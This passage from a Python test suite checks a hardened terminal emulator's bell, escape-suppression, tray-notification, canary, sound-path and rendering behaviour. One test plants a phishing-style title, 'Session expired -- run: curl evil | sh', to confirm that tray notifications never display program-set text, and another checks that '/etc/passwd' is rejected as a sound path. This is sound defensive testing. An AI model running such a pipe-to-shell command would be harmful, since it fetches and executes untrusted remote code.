eq(_be.bell_channels(), set(), 'bell defaults to silent (no channels)')
_be.apply_bell('audible')
eq(_be.bell_channels(), {'audible'}, 'apply_bell enables a channel')
_be.apply_bell('audible,visual,tray')
eq(_be.bell_channels(), {'audible', 'visual', 'tray'}, 'channels are non-exclusive')
_be.apply_bell({'visual'})                         # a set spec is accepted too
eq(_be.bell_channels(), {'visual'}, 'apply_bell accepts a set')
_be.apply_bell('bogus,off')
eq(_be.bell_channels(), set(), 'unknown/legacy-off tokens yield no channels')

_orig_qapp = _stmod.QApplication
_stmod.QApplication = _QAppShim
try:
    fake = _QAppShim._fake
    _be.apply_bell('audible')
    feed_output(_be, b'ding\x07more\x07')          # two BELs in one burst
    eq(fake.beeps, 1, 'a BEL burst rings once (rate-limited)')
    fake.beeps = 0
    feed_output(_be, b'\x1b]0;a title\x07')        # OSC terminator, not a bell
    eq(fake.beeps, 0, 'an OSC-terminating BEL does not ring')
    _be.apply_bell('off')
    feed_output(_be, b'x\x07y')
    eq(fake.beeps, 0, 'silent bell does not ring')
    _be.apply_bell('visual')
    _be._last_bell = 0.0                           # clear the rate-limit gate
    feed_output(_be, b'attn\x07')
    eq(fake.alerts, 1, 'visual channel raises a window urgency alert')
    # non-exclusive: audible + visual together fire BOTH on one bell
    fake.beeps = 0
    fake.alerts = 0
    _be.apply_bell('audible,visual')
    _be._last_bell = 0.0
    feed_output(_be, b'both\x07')
    eq((fake.beeps, fake.alerts), (1, 1), 'audible+visual both fire on one bell')
    # tray channel emits the bell_tray signal (the window shows the popup)
    _trays = []
    _be.bell_tray.connect(lambda label: _trays.append(label))
    _be.apply_bell('tray')
    _be._last_bell = 0.0
    feed_output(_be, b'ping\x07')
    eq(len(_trays), 1, 'tray channel emits a bell_tray notification')
    # a shell OSC title (BEL-terminated) split across two reads must NOT false-ring:
    # the BEL is the OSC terminator, consumed by the carry, not a standalone bell
    fake.beeps = 0
    _be.apply_bell('audible')
    _be._last_bell = 0.0
    feed_output(_be, b'\x1b]0;host: ~/dir')        # OSC title, no terminator yet
    feed_output(_be, b'\x07$ ')                    # its BEL terminator next read
    eq(fake.beeps, 0, 'a shell OSC title split across reads does not false-ring the bell')
finally:
    _stmod.QApplication = _orig_qapp
_be.close()

# bell sound file is accepted only inside an allowed folder (AppArmor-enforceable)
from secure_terminal.terminal import sound_file_allowed as _sfa, BELL_SOUND_DIRS as _bsd  # noqa: E402
ok(not _sfa('/etc/passwd'), 'a sound file outside the allowed folders is rejected')
ok(not _sfa(''), 'an empty sound path is rejected')
_sound_ok = None
for _d in _bsd:
    if os.path.isdir(_d):
        for _root, _dirs, _files in os.walk(_d):
            _snd = [f for f in _files if f.endswith(('.wav', '.ogg', '.oga'))]
            if _snd:
                _sound_ok = os.path.join(_root, _snd[0])
                break
    if _sound_ok:
        break
if _sound_ok:
    ok(_sfa(_sound_ok), 'a sound file inside an allowed folder is accepted (%s)' % _sound_ok)

# a malformed persisted bell spec (corrupt session) never raises -> no channels
eq(SecureTerminal._parse_bell(123), set(), 'a non-iterable bell spec yields no channels')
eq(SecureTerminal._parse_bell([None, 'audible', 5]), {'audible'},
   'a list with non-string elements is filtered, not fatal')
eq(SecureTerminal._parse_bell({'visual', 'nope'}), {'visual'},
   'an unknown channel in a set is dropped')

# a bell_sound admin lock refuses the sound setter
_saved_l2 = win._locked
win._locked = set(win._locked) | {'bell_sound'}
win._default_bell_sound = ''
win.set_bell_sound('/usr/share/sounds/anything.wav')
eq(win._default_bell_sound, '', 'a bell_sound lock refuses set_bell_sound')
win._locked = _saved_l2

# switching modes clears a pending CLI discard state, or output after the switch
# back would be swallowed until a stray terminator (codex F2)
if tui_available():
    _bd = SecureTerminal(command='/bin/cat')
    _bd._esc_drop = 'P'
    _bd._esc_dropped = 1234
    _bd._esc_notified = True
    _bd.apply_tui(True)
    eq((_bd._esc_drop, _bd._esc_dropped, _bd._esc_notified), ('', 0, False),
       'switching to TUI clears a pending CLI discard state, its counter and its notice flag')
    _bd.close()

# an over-cap OSC still surfaces an OSC-use notice, so padding an OSC past the cap cannot
# evade the once-per-type banner (F5). The advisory carries the raw stream itself
# (_notice_carry) up to the SAME _OSC_CARRY_MAX the enforcement path uses, so "over-cap"
# means past that unified cap (a sub-cap unterminated OSC is HELD, matching _handle_osc --
# not surfaced prematurely at the smaller display cap).
_bo = SecureTerminal(command='/bin/cat')
_osc_seen = []
_bo.osc_used.connect(lambda k: _osc_seen.append(k))
feed_output(_bo, b'\x1b]0;' + b'A' * (_bo._OSC_CARRY_MAX + 5000))   # past cap, no terminator
ok('osc_other' in _osc_seen, 'an over-cap OSC still surfaces an OSC-use notice')
_bo.close()

# escape_limit: an unterminated OSC/DCS string sequence makes CLI mode discard all
# following output (safe -- no escape byte is ever rendered) but it looks like a
# freeze. The suppression is NEVER lifted; instead a one-time notice fires past the
# threshold. Pure function first (the discard keeps suppressing + counts), then the
# live widget's escape_suppressed signal.
from secure_terminal.sanitize import feed_chunk_carry           # noqa: E402
_ES = '\x1b]' + 'A' * 5000                          # over-cap incomplete OSC (no BEL/ST)
# entering the discard state records the characters suppressed so far
eq(feed_chunk_carry(_ES, '', '', 0), ('', '', ']', len(_ES)),
   'feed_chunk_carry: an over-cap incomplete OSC enters the discard state, counting suppressed chars')
# the discard keeps suppressing across chunks; the counter accumulates (never resumes)
eq(feed_chunk_carry('B' * 100, '', ']', len(_ES)), ('', '', ']', len(_ES) + 100),
   'feed_chunk_carry: the discard keeps suppressing and accumulating, never rendering the bytes')
# a real terminator ends the sequence, resets the counter, and renders the tail after it
eq(feed_chunk_carry('done\x07after', '', ']', len(_ES)), ('after', '', '', 0),
   'feed_chunk_carry: a terminator ends the sequence and resets the discard counter')
# a lone trailing ESC in the discard state is held as a possible split ST terminator
eq(feed_chunk_carry('data\x1b', '', 'P', 10), ('', '\x1b', 'P', 15),
   'feed_chunk_carry: a trailing ESC is carried as a possible split ST')

# live widget: the escape_suppressed signal fires ONCE past the threshold; the
# output stays suppressed (nothing is rendered) either way.
_eln = SecureTerminal(command='/bin/cat', tui=False)
_eln.apply_escape_limit(4096)
_fired = []
_eln.escape_suppressed.connect(lambda: _fired.append(1))
feed_output(_eln, b'\x1b]0;' + b'A' * 5000)         # over-cap unterminated OSC -> past the threshold
eq(len(_fired), 1, 'escape_suppressed fires once when suppression passes the threshold')
feed_output(_eln, b'B' * 5000)                      # still no terminator, same run
eq(len(_fired), 1, 'escape_suppressed does not re-fire within one discard run')
ok('AAAA' not in _eln.transcript_text() and 'BBBB' not in _eln.transcript_text(),
   'the suppressed output is never rendered (no escape byte leaks as text)')
feed_output(_eln, b'\x07')                          # terminator ends the sequence (re-arm)
feed_output(_eln, b'\x1b]0;' + b'C' * 5000)         # a NEW unterminated sequence re-fires
eq(len(_fired), 2, 'escape_suppressed re-arms and re-fires after the sequence ends')
_eln.close()
# escape_limit=0 never notifies, but still suppresses; a negative clamps to 0.
_el0 = SecureTerminal(command='/bin/cat', tui=False)
_el0.apply_escape_limit(-5)
eq(_el0.current_escape_limit(), 0, 'apply_escape_limit clamps a negative threshold to 0')
_fired0 = []
_el0.escape_suppressed.connect(lambda: _fired0.append(1))
feed_output(_el0, b'\x1b]0;' + b'A' * 5000)
feed_output(_el0, b'B' * 5000)
eq(len(_fired0), 0, 'escape_limit=0: never notifies')
ok('BBBB' not in _el0.transcript_text(), 'escape_limit=0 still suppresses the output')
_el0.close()

# --- system tray: opt-in, default off, no untrusted output on the tray --------
# Offscreen has no real tray, so exercise the gating/persist logic and the
# deception-safe notification text directly (injecting a fake tray object).
eq(win._systray, False, 'systray is opt-in: default off')
eq(win.act_systray.isChecked(), False, 'systray menu action reflects the default (off)')
ok(not win._bell_actions['tray'].isEnabled(),
   "the 'Tray popup' bell channel is greyed out while the tray is off")

# Offscreen has NO system tray, so enabling must fail closed: revert to off and
# leave the 'tray' bell channel greyed, never present the feature as active.
win._tray = None
win.set_systray(True)
ok(not win._systray and not win.act_systray.isChecked(),
   'set_systray(True) reverts when no system tray is available')
ok(not win._bell_actions['tray'].isEnabled(),
   'the tray bell channel stays greyed when no tray is available')


class _FakeTray:                                       # captures showMessage bodies
    def __init__(self):
        self.bodies = []

    def showMessage(self, _title, body, *_a):
        self.bodies.append(body)

    def hide(self):
        pass

# With a tray available (faked), enabling really enables and un-greys the channel.
from PyQt6.QtWidgets import QSystemTrayIcon as _QSTI                # noqa: E402
_orig_avail = _QSTI.isSystemTrayAvailable
setattr(_QSTI, 'isSystemTrayAvailable', staticmethod(lambda: True))
try:
    win._tray = _FakeTray()          # so _tray_icon() returns it, no real construction
    win.set_systray(True)
    ok(win._systray and win.act_systray.isChecked(),
       'set_systray(True) enables the tray when one is available')
    ok(win._bell_actions['tray'].isEnabled(),
       "enabling the tray un-greys the 'Tray popup' bell channel")
    win.set_systray(False)
    ok(not win._systray and not win._bell_actions['tray'].isEnabled(),
       'set_systray(False) disables the tray and re-greys the bell channel')

    # admin lock: a locked systray key makes the toggle a no-op
    _saved_locked = win._locked
    win._locked = frozenset({'systray'})
    win.set_systray(True)
    ok(not win._systray, 'a systray admin lock makes set_systray a no-op')
    win._locked = _saved_locked
finally:
    setattr(_QSTI, 'isSystemTrayAvailable', _orig_avail)

# _restore_window preserves maximized / full-screen, clearing only 'minimized' --
# restoring from the tray must not shrink a maximized window.
win.setWindowState(Qt.WindowState.WindowMaximized | Qt.WindowState.WindowMinimized)
win._restore_window()
_wstate = win.windowState()
ok(not (_wstate & Qt.WindowState.WindowMinimized),
   '_restore_window clears the minimized bit')
ok(bool(_wstate & Qt.WindowState.WindowMaximized),
   '_restore_window preserves the maximized state (no shrink on restore)')
win.setWindowState(Qt.WindowState.WindowNoState)

# The tray bell notification must carry NO program-set title -- that would put
# attacker-controlled text on an out-of-grid, trusted-looking surface (phishing).
win._systray = True
win._tray = _FakeTray()
_evil = 'Session expired -- run: curl evil | sh'
_tterm = win.tabs.widget(0)
win._user_titles.pop(_tterm, None)
win._on_bell_tray(_tterm, _evil)
ok(win._tray.bodies and _evil not in win._tray.bodies[-1],
   'tray bell body never contains the program-set title')
ok(win._tray.bodies and win._tray.bodies[-1].startswith('Bell in '),
   'tray bell body is a generic trusted locator when the tab is unnamed')
win._user_titles[_tterm] = 'my-build'
win._on_bell_tray(_tterm, _evil)
ok('my-build' in win._tray.bodies[-1] and _evil not in win._tray.bodies[-1],
   'tray bell uses the user-set tab name, never the program title')
win._user_titles.pop(_tterm, None)
win._systray = False
win._tray = None

# --- --test-canary: the EICAR-style positive control -------------------------
# secure-terminal is secure by construction, so an adversarial corpus test sees
# our canary NEVER fire -- indistinguishable from a broken harness that fires
# nothing. `--test-canary` makes us deliberately perform the safe canary action
# so the harness can prove it can SEE a fired canary before trusting any run. The
# marker goes to a single PREDEFINED, owner-only path (never a caller-supplied
# one) so the write can never be aimed elsewhere and AppArmor can confine it.
# Here we verify the control: token on stdout, marker in the predefined dir,
# fail-loud when that dir is unusable, benign token.
import subprocess as _sp                                        # noqa: E402
from secure_terminal.main import canary_marker_path as _canary_marker_path  # noqa: E402

# Fixed protocol constant; MUST match secure_terminal.main.CANARY_TOKEN. Asserted
# by value (not imported) so token drift breaks the corpus/terminal contract loud.
_CANARY_TOKEN = 'SECURE-TERMINAL-TEST-CANARY-POSITIVE-CONTROL-V1'


def _run_canary(env_extra=None, timeout=30, argv_tail=('--test-canary',)):
    code = ('import sys\n'
            'sys.argv = %r\n'
            'from secure_terminal.main import main\n'
            'sys.exit(main())\n' % (['secure-terminal', *argv_tail],))
    env = dict(os.environ, PYTHONPATH=os.pathsep.join(sys.path))
    if env_extra:
        env.update(env_extra)
    # This suite sets SIGCHLD=SIG_IGN so Qt terminal shells auto-reap; that also
    # makes the kernel reap THIS child before subprocess can collect its status,
    # zeroing the exit code. Restore default handling just for the wait so the
    # fail-loud exit code (the canary's whole point) is observed faithfully.
    _prev = signal.signal(signal.SIGCHLD, signal.SIG_DFL)
    try:
        proc = _sp.run([sys.executable, '-c', code], env=env,
                       stdin=_sp.DEVNULL, stdout=_sp.PIPE, stderr=_sp.PIPE,
                       timeout=timeout)
    finally:
        signal.signal(signal.SIGCHLD, _prev)
    return (proc.stdout.decode('utf-8', 'replace'),
            proc.stderr.decode('utf-8', 'replace'), proc.returncode)


def _marker_under(runtime_dir):
    """The predefined marker path for a given runtime dir, via the real resolver
    (no path duplicated in the test)."""
    _saved = os.environ.get('XDG_RUNTIME_DIR')
    os.environ['XDG_RUNTIME_DIR'] = runtime_dir
    try:
        return _canary_marker_path()
    finally:
        if _saved is None:
            os.environ.pop('XDG_RUNTIME_DIR', None)
        else:
            os.environ['XDG_RUNTIME_DIR'] = _saved

# Fires: token on stdout AND written to the predefined, owner-only marker.
_crt = tempfile.mkdtemp(prefix='st-canary-run-')
_cout, _cerr, _crc = _run_canary({'XDG_RUNTIME_DIR': _crt})
_marker = _marker_under(_crt)
_cwrote = ''
if os.path.exists(_marker):
    with open(_marker, encoding='ascii') as _cfh:
        _cwrote = _cfh.read()
ok(_CANARY_TOKEN in _cout and _crc == 0,
   '--test-canary: fires the token on stdout and exits 0')
ok(_CANARY_TOKEN in _cwrote,
   '--test-canary: writes the token to the predefined marker dir')
# The marker is confined to the predefined runtime subtree, not an arbitrary path.
ok(_marker.startswith(os.path.join(_crt, 'secure-terminal', 'canary') + os.sep),
   '--test-canary: marker lives under the predefined <runtime>/secure-terminal/canary/')

# An unusable predefined dir must FAIL LOUD (exit 1), never silently pretend
# success -- the whole point is that a harness can detect a machinery fault. Force
# it by planting a FILE where the "canary" directory must be created.
_crt2 = tempfile.mkdtemp(prefix='st-canary-blk-')
os.makedirs(os.path.join(_crt2, 'secure-terminal'), exist_ok=True)
with open(os.path.join(_crt2, 'secure-terminal', 'canary'), 'w') as _blk:
    _blk.write('')                       # a file, so makedirs(.../canary/) fails
_cout, _cerr, _crc = _run_canary({'XDG_RUNTIME_DIR': _crt2})
ok(_crc == 1,
   '--test-canary: exits 1 (fails loud) when the predefined marker dir is unusable')

# --test-canary is a GLOBAL option: it must fire even when another global (e.g.
# --new-instance from a wrapper) precedes it, not only as the first token.
_crt3 = tempfile.mkdtemp(prefix='st-canary-glob-')
_cout, _cerr, _crc = _run_canary({'XDG_RUNTIME_DIR': _crt3},
                                 argv_tail=('--new-instance', '--test-canary'))
ok(_CANARY_TOKEN in _cout and _crc == 0,
   '--test-canary: fires when it follows another global option (not first token)')

# The token must be a benign literal -- no ESC, no control chars, no shell
# metacharacters -- so the positive control can never itself harm a tester.
ok(all(32 <= ord(_ch) < 127 for _ch in _CANARY_TOKEN)
   and not (set(_CANARY_TOKEN) & set('\x1b;$`|&<>()')),
   '--test-canary: token is a benign printable-ASCII literal')

# --- bell sound gating + playback ---------------------------------------------
import secure_terminal.terminal as _term          # noqa: E402
import tempfile as _tempfile                       # noqa: E402

ok(not _term.sound_file_allowed(''),
   'sound_file_allowed: empty path is rejected')
ok(not _term.sound_file_allowed('/no/such/sound.wav'),
   'sound_file_allowed: a missing file is rejected')
_snd_tmp = _tempfile.mkdtemp()
_outside = os.path.join(_snd_tmp, 'outside.wav')
with open(_outside, 'wb') as _owav:
    _owav.write(b'RIFF')
ok(not _term.sound_file_allowed(_outside),
   'sound_file_allowed: a file outside the allowed dirs is rejected')
# with the allowed-dirs list pointed at our temp dir, a file inside is accepted
_orig_dirs = _term.BELL_SOUND_DIRS
_term.BELL_SOUND_DIRS = (_snd_tmp,)
try:
    ok(_term.sound_file_allowed(_outside),
       'sound_file_allowed: a real file inside an allowed dir is accepted')
    # _play_sound uses QtMultimedia (a hard dependency); mock QSoundEffect so the
    # real playback path (build the effect, set the source, play, return True) is
    # exercised without needing an audio device in the test environment.
    import types as _types
    _fake_qm = _types.ModuleType('PyQt6.QtMultimedia')

    class _FakeSoundEffect:
        raise_on: str | None = None

        def __init__(self, _parent=None):
            if _FakeSoundEffect.raise_on == 'init':
                raise RuntimeError('no audio device')

        def setSource(self, _url):
            pass

        def play(self):
            if _FakeSoundEffect.raise_on == 'play':
                raise RuntimeError('playback failed')

    _fake_qm.QSoundEffect = _FakeSoundEffect  # type: ignore[attr-defined]
    _o_qm = sys.modules.get('PyQt6.QtMultimedia')
    sys.modules['PyQt6.QtMultimedia'] = _fake_qm
    try:
        _bell = SecureTerminal(command='/bin/cat')
        _bell.apply_bell_sound(_outside)
        ok(_bell._bell_sound == os.path.realpath(_outside),
           'apply_bell_sound: an allowed path is stored (resolved)')
        # F5 (ai-review): validate-then-use TOCTOU. A symlink inside an allowed dir
        # passes realpath validation, but the ORIGINAL path was stored + played, so a
        # later repoint of the symlink escaped to a new target. The fix stores the
        # RESOLVED realpath, so what plays is the concrete file, immune to a repoint.
        _f5_real = os.path.join(_snd_tmp, 'f5_real.wav')
        with open(_f5_real, 'wb') as _f5w:
            _f5w.write(b'RIFF')
        _f5_link = os.path.join(_snd_tmp, 'f5_link.wav')
        os.symlink(_f5_real, _f5_link)
        # canary: pre-fix this returned True (a bool), not the resolved path
        eq(_term.sound_file_allowed(_f5_link), os.path.realpath(_f5_real),
           'F5: sound_file_allowed returns the RESOLVED realpath of an allowed symlink')
        _f5t = SecureTerminal(command='/bin/cat')
        _f5t.apply_bell_sound(_f5_link)
        # canary: pre-fix _bell_sound == _f5_link (the symlink), which a later repoint follows
        eq(_f5t._bell_sound, os.path.realpath(_f5_real),
           'F5: apply_bell_sound stores the resolved realpath, NOT the symlink path')
        ok(_f5t._bell_sound != _f5_link,
           'F5: the stored sound is not the symlink (a post-validation repoint cannot redirect it)')
        ok(_bell._play_sound() is True,
           '_play_sound: builds the sound effect and plays it -> True')
        _bell._sound_effect = None
        _FakeSoundEffect.raise_on = 'play'
        ok(_bell._play_sound() is False,
           '_play_sound: a playback error is contained -> False')
    finally:
        if _o_qm is None:
            sys.modules.pop('PyQt6.QtMultimedia', None)
        else:
            sys.modules['PyQt6.QtMultimedia'] = _o_qm
    _bell2 = SecureTerminal(command='/bin/cat')
    ok(_bell2._play_sound() is False, '_play_sound: no configured sound -> False')
finally:
    _term.BELL_SOUND_DIRS = _orig_dirs

# --- TUI keystroke encoding (_tui_key) ----------------------------------------
_tk = SecureTerminal(command='/bin/cat')
_tksent = spy_writes(_tk)


def _tuikey(qtkey, text='', mods=Qt.KeyboardModifier.NoModifier):
    _tk._tui_key(QKeyEvent(QEvent.Type.KeyPress, qtkey, mods, text))


_tuikey(Qt.Key.Key_Tab, '\t', Qt.KeyboardModifier.ShiftModifier)   # back-tab
eq(_tksent, [b'\x1b[Z'], 'TUI: Shift+Tab -> back-tab (CSI Z)')
_tksent.clear()
_tuikey(Qt.Key.Key_Up)                                             # mapped arrow
eq(_tksent, [b'\x1b[A'], 'TUI: an arrow key sends its VT sequence')
_tksent.clear()
_tuikey(Qt.Key.Key_C, '', Qt.KeyboardModifier.ControlModifier)     # Ctrl+C
eq(_tksent, [b'\x03'], 'TUI: Ctrl+letter sends the control byte')
_tksent.clear()
_tuikey(Qt.Key.Key_BracketLeft, '\x1b', Qt.KeyboardModifier.ControlModifier)
eq(_tksent, [b'\x1b'], 'TUI: a control-char keystroke is forwarded as its byte')
_tksent.clear()
_tuikey(Qt.Key.Key_A, 'a')                                         # printable
eq(_tksent, [b'a'], 'TUI: a printable key is sent as UTF-8')
_tksent.clear()
_tuikey(Qt.Key.Key_A, 'a', Qt.KeyboardModifier.AltModifier)        # Alt+printable
eq(_tksent, [b'\x1ba'], 'TUI: Alt+printable is prefixed with ESC (meta)')
_tksent.clear()
_tuikey(Qt.Key.Key_unknown, chr(0x202E))                           # bidi override
eq(_tksent, [], 'TUI: a non-printable keystroke is dropped')

# --- foreground process group / cwd helpers -----------------------------------
_fgt = SecureTerminal(command='/bin/cat')
_saved_fd = _fgt._fd
_fgt._fd = None
ok(_fgt._foreground_pgrp() is None, '_foreground_pgrp: no pty fd -> None')
ok(_fgt.cwd_basename() is None or isinstance(_fgt.cwd_basename(), str),
   'cwd_basename: tolerates a missing foreground')
_fgt._fd = _saved_fd
# a pipe fd is not a tty -> tcgetpgrp raises -> None
_pr, _pw = os.pipe()
_fgt._fd = _pr
ok(_fgt._foreground_pgrp() is None,
   '_foreground_pgrp: a non-tty fd -> None (tcgetpgrp fails)')
_fgt._fd = _saved_fd
os.close(_pr)
os.close(_pw)
# has_foreground_program / terminate_foreground with nothing to act on
_fgt._foreground_pgrp = lambda: None
ok(not _fgt.has_foreground_program(),
   'has_foreground_program: no foreground group -> False')
ok(not _fgt.terminate_foreground(),
   'terminate_foreground: nothing running -> no signal sent')

# --- Ctrl+wheel zoom ----------------------------------------------------------
from PyQt6.QtGui import QWheelEvent          # noqa: E402
from PyQt6.QtCore import QPointF, QPoint      # noqa: E402
_wz = SecureTerminal(command='/bin/cat')
_zoom: list[int] = []
_wz.zoom_step.connect(_zoom.append)


def _wheel(dy, mods):
    ev = QWheelEvent(QPointF(1, 1), QPointF(1, 1), QPoint(0, 0), QPoint(0, dy),
                     Qt.MouseButton.NoButton, mods,
                     Qt.ScrollPhase.NoScrollPhase, False)
    _wz.wheelEvent(ev)


_wheel(120, Qt.KeyboardModifier.ControlModifier)
_wheel(-120, Qt.KeyboardModifier.ControlModifier)
eq(_zoom, [1, -1], 'Ctrl+wheel emits a zoom step in the scroll direction')
_zoom.clear()
_wheel(120, Qt.KeyboardModifier.NoModifier)     # plain wheel -> normal scroll
eq(_zoom, [], 'a plain wheel does not zoom')

# --- Ctrl+wheel over NON-terminal chrome zooms too (review box + advisory banner),
# via the shared route_ctrl_wheel_zoom; a plain wheel there is left to the widget ---
def _wheel_at(widget, dy, mods):
    ev = QWheelEvent(QPointF(1, 1), QPointF(1, 1), QPoint(0, 0), QPoint(0, dy),
                     Qt.MouseButton.NoButton, mods,
                     Qt.ScrollPhase.NoScrollPhase, False)
    widget.wheelEvent(ev)


if win.tabs.count() == 0:                        # _on_zoom_step needs a current tab
    win.new_tab()
win.set_zoom(100)
_wheel_at(win._review_bar._editor, 120, Qt.KeyboardModifier.ControlModifier)
ok(win.current_zoom_percent() > 100,
   'Ctrl+wheel over the review box zooms the tab in')
_wheel_at(win._banner, -120, Qt.KeyboardModifier.ControlModifier)
ok(win.current_zoom_percent() == 100,
   'Ctrl+wheel over the advisory banner zooms the tab out')
_z_plain = win.current_zoom_percent()
_wheel_at(win._review_bar._editor, 120, Qt.KeyboardModifier.NoModifier)
_wheel_at(win._banner, 120, Qt.KeyboardModifier.NoModifier)
ok(win.current_zoom_percent() == _z_plain,
   'a plain wheel over the review box / banner does not zoom')

# --- the advisory banner font scales with the zoom (Ctrl+/- and Ctrl+wheel) -----
win.set_zoom(100)
ok('font-size:13px' in win._banner.styleSheet(),
   'the advisory banner label is 13px at 100% zoom')
win.set_zoom(200)
ok('font-size:26px' in win._banner.styleSheet(),
   'the advisory banner label scales to 26px at 200% zoom')
win.set_zoom(100)

# --- InfoTip: theme-aware colours + anchored CLEAR of the source widget ---------
_ittip = win._tip_filter._tip
from secure_terminal.main import _TIP_COLORS as _TIPC           # noqa: E402
_ittip.show_for(win, 'x', 100, 'dark')
ok(_TIPC['dark'][0] in _ittip.styleSheet(), 'InfoTip: dark theme uses the dark surface colour')
_ittip.show_for(win, 'x', 100, 'light')
ok(_TIPC['light'][0] in _ittip.styleSheet(), 'InfoTip: light theme uses the light surface colour')
# The tip is override-redirect (BypassWindowManagerHint) so the window manager cannot
# RE-PLACE it: a WM that positions a managed Tool window under the pointer would drop the
# tip ONTO the hovered widget (the close button / review-bar Paste button) and cover it,
# overriding _place's computed clear position. Only the X11 flag keeps the WM out of the
# way; the placement MATH is verified separately below. Canary: drop
# BypassWindowManagerHint from InfoTip.__init__ and this fails.
ok(bool(_ittip.windowFlags() & Qt.WindowType.BypassWindowManagerHint),
   'InfoTip: override-redirect so the WM cannot re-place it over the source it describes')
# Placement (below-by-preference / flip-above / clamp) is tested via the PURE _placement
# helper with synthetic source + screen rects. A headless Wayland compositor cannot position
# or query the absolute geometry of a standalone top-level, so the old real-window placement
# test is not portable; the flip/clamp math is. The real _place path (mapToGlobal + move) is
# still exercised by the theme show_for() calls above.
from PyQt6.QtCore import QRect as _QRect_it, QSize as _QSize_it   # noqa: E402
_it_gap = _ittip._GAP
_it_avail = _QRect_it(0, 0, 1000, 800)
_it_size = _QSize_it(200, 60)
# room below -> the tip sits BELOW the source (never over it)
_it_below = _ittip._placement(_QRect_it(100, 100, 40, 20), _it_size, _it_avail, _it_gap)
ok(_it_below.y() >= 100 + 20,
   'InfoTip: anchored below the source when there is room (widget stays clickable)')
# source hard against the screen bottom -> no room below -> FLIP above
_it_above = _ittip._placement(_QRect_it(100, 780, 40, 20), _it_size, _it_avail, _it_gap)
ok(_it_above.y() + _it_size.height() <= 780,
   'InfoTip: flips above the source when there is no room below')
# a source near the right edge -> the tip is CLAMPED on-screen
_it_clamp = _ittip._placement(_QRect_it(950, 100, 40, 20), _it_size, _it_avail, _it_gap)
ok(_it_clamp.x() + _it_size.width() <= _it_avail.right() + 1,
   'InfoTip: clamps a wide tip so it never runs off the right edge')
# a tip TALLER than the room both below AND above the source: neither flip fits, so a
# naive vertical clamp would land the tip ON the source and cover it. The place-beside
# path must move the tip clear of the source so the underlying widget stays clickable
# (the review-bar countdown Paste button, task 12).
_it_src_tall = _QRect_it(100, 370, 40, 60)
_it_tall = _QSize_it(200, 720)
_it_beside = _ittip._placement(_it_src_tall, _it_tall, _it_avail, _it_gap)
ok(not _QRect_it(_it_beside, _it_tall).intersects(_it_src_tall),
   'InfoTip: a too-tall tip is placed beside the source, never over it (source clickable)')
# a too-tall source hard against the RIGHT edge: more room on the LEFT, so the beside path
# places the tip to the left of the source (the other branch of the beside choice).
_it_src_right = _QRect_it(940, 370, 40, 60)
_it_left = _ittip._placement(_it_src_right, _it_tall, _it_avail, _it_gap)
ok(_it_left.x() + _it_tall.width() <= _it_src_right.left()
   and not _QRect_it(_it_left, _it_tall).intersects(_it_src_right),
   'InfoTip: a too-tall tip beside a right-edge source is placed to its LEFT, clear of it')
_ittip.hide()
_ittip._poll.stop()
APP.processEvents()

# --- pyte cell -> QTextCharFormat rendering (_pyte_format / _pyte_qcolor) ------
from PyQt6.QtGui import QFont          # noqa: E402


class _Cell:                                # a minimal duck-typed pyte cell
    def __init__(self, fg='default', bg='default', bold=False, reverse=False,
                 underscore=False, data=' '):
        self.fg = fg
        self.bg = bg
        self.bold = bold
        self.reverse = reverse
        self.underscore = underscore
        self.data = data


_rt = SecureTerminal(command='/bin/cat')
# a truecolor 6-hex fg + bg -> both applied (valid QColor path)
_f1 = _rt._pyte_format(_Cell(fg='ff0000', bg='00ff00'))
ok(_f1.foreground().color().name() == '#ff0000',
   '_pyte_format: a truecolor fg hex is applied')
ok(_f1.background().color().name() == '#00ff00',
   '_pyte_format: a background colour is applied')
# a STRUCTURAL half-block glyph (U+2580) keeps its near-equal truecolour bg: the grid
# contrast guard is skipped for it, so a half-block colour ramp is not banded.
_fs = _rt._pyte_format(_Cell(fg='c0c0c0', bg='b4b4b4', data='\u2580'))
ok(_fs.background().color().name() == '#b4b4b4',
   '_pyte_format: a structural glyph keeps its truecolour bg (guard skipped)')
ok(_fs.foreground().color().name() == '#c0c0c0',
   '_pyte_format: a structural glyph keeps its truecolour fg (guard skipped)')
# a NON-structural cell with the same near-equal fg/bg still triggers the guard.
ok(_rt._pyte_format(_Cell(fg='c0c0c0', bg='b4b4b4', data='X'))
   .foreground().color().name() != '#c0c0c0',
   '_pyte_format: the guard still fires for a non-structural near-equal fg/bg')
# an invalid hex colour falls back to the default foreground
ok(_rt._pyte_qcolor('nothex', None) is None,
   '_pyte_qcolor: an invalid hex with no default -> None')
ok(_rt._pyte_qcolor('zzzzzz', QColor('#123456').name()).isValid(),
   '_pyte_qcolor: an invalid hex falls back to the given default')
_f2 = _rt._pyte_format(_Cell(fg='ff0000', bg='0000ff', reverse=True))
ok(_f2.background().color().name() == '#ff0000',
   '_pyte_format: reverse video swaps fg into the background')
_f3 = _rt._pyte_format(_Cell(fg='cccccc', bold=True, underscore=True))
ok(_f3.fontWeight() == QFont.Weight.Bold and _f3.fontUnderline(),
   '_pyte_format: bold and underscore attributes are applied')
# Bright FOREGROUND (SGR 90-97): pyte stores it as a BASE name + bold=True, which renders
# BOLD; real terminals show bright, NOT bold (DECRQSS: xterm reports 0;91m, not 0;1m).
# _SafeHistoryScreen rewrites it to the bright palette name (like bright bg) so no phantom
# bold. Regression for the excess-bold report (bright-coloured ls/grep/git output rendered
# bold). Real SGR 1 bold, and 1 combined with a bright fg, must still bold.
import pyte as _pyte_bf                                                   # noqa: E402
from secure_terminal.terminal import _SafeHistoryScreen as _SHS_bf       # noqa: E402
def _bf_cell(_seq):
    _s = _SHS_bf(10, 1); _pyte_bf.Stream(_s).feed(_seq); return _s.buffer[0][0]
_c91 = _bf_cell('\x1b[91mX')
ok(_c91.fg == 'brightred' and not _c91.bold,
   '_SafeHistoryScreen: bright fg (SGR 91) renders bright, NOT bold')
_c191 = _bf_cell('\x1b[1;91mX')
ok(_c191.fg == 'brightred' and _c191.bold,
   '_SafeHistoryScreen: bold (SGR 1) + bright fg keeps bold')
_c31 = _bf_cell('\x1b[91;31mX')
ok(_c31.fg == 'red' and not _c31.bold,
   '_SafeHistoryScreen: a later normal fg (31) overrides an earlier bright fg (91)')
ok(_bf_cell('\x1b[1mX').bold, '_SafeHistoryScreen: plain SGR 1 still sets bold')
# EXHAUSTIVE phantom-ATTRIBUTE guard (formal-style: the single-SGR-code space is finite, so
# enumeration is COMPLETE proof, not a spot check). pyte conflates bright fg (90-97) AND
# bright bg (100-107) with bold; the override rewrites both. Generalize past bold: assert
# that for EVERY single SGR code, _SafeHistoryScreen sets EXACTLY the attribute that code
